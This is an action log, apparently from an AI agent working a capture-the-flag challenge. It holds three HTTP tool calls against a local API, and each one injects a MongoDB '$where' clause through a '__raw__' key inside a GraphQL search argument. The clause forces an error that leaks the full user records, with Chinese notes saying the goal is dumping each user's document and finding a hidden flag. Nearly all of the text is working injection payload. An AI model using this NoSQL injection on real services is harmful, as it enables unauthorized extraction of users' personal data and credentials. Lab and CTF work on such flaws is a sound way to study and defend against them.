# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"t2_dump_user1","params":{"body":"{\"query\":\"query { users(search: \\\"{\\\\\\\"username\\\\\\\": \\\\\\\"user1\\\\\\\", \\\\\\\"__raw__\\\\\\\": {\\\\\\\"$where\\\\\\\": \\\\\\\"throw new Error(JSON.stringify(this))\\\\\\\"}}\\\", options: \\\"{}\\\") { username email flag } }\"}","content-type":"application/json","method":"POST","save-packet":true,"timeout":10,"url":"http://127.0.0.1:5003/api/users"},"reason":"用 $where dump user1 完整文档，确认非 admin 用户是否存在隐藏 flag 字段","tool_name":"do_http_request"},{"identifier":"t2_dump_user2","params":{"body":"{\"query\":\"query { users(search: \\\"{\\\\\\\"username\\\\\\\": \\\\\\\"user2\\\\\\\", \\\\\\\"__raw__\\\\\\\": {\\\\\\\"$where\\\\\\\": \\\\\\\"throw new Error(JSON.stringify(this))\\\\\\\"}}\\\", options: \\\"{}\\\") { username email flag } }\"}","content-type":"application/json","method":"POST","save-packet":true,"timeout":10,"url":"http://127.0.0.1:5003/api/users"},"reason":"用 $where dump user2 完整文档","tool_name":"do_http_request"},{"identifier":"t2_dump_user3","params":{"body":"{\"query\":\"query { users(search: \\\"{\\\\\\\"username\\\\\\\": \\\\\\\"user3\\\\\\\", \\\\\\\"__raw__\\\\\\\": {\\\\\\\"$where\\\\\\\": \\\\\\\"throw new Error(JSON.stringify(this))\\\\\\\"}}\\\", options: \\\"{}\\\") { username email flag } }\"}","content-type":"application/json","method":"POST","save-packet":true,"timeout":10,"url":"http://127.0.0.1:5003/api/users"},"reason":"用 $where dump user3 完整文档","tool_name":"do_http_request"}],"identifier":"dump_all_user_docs"}
```

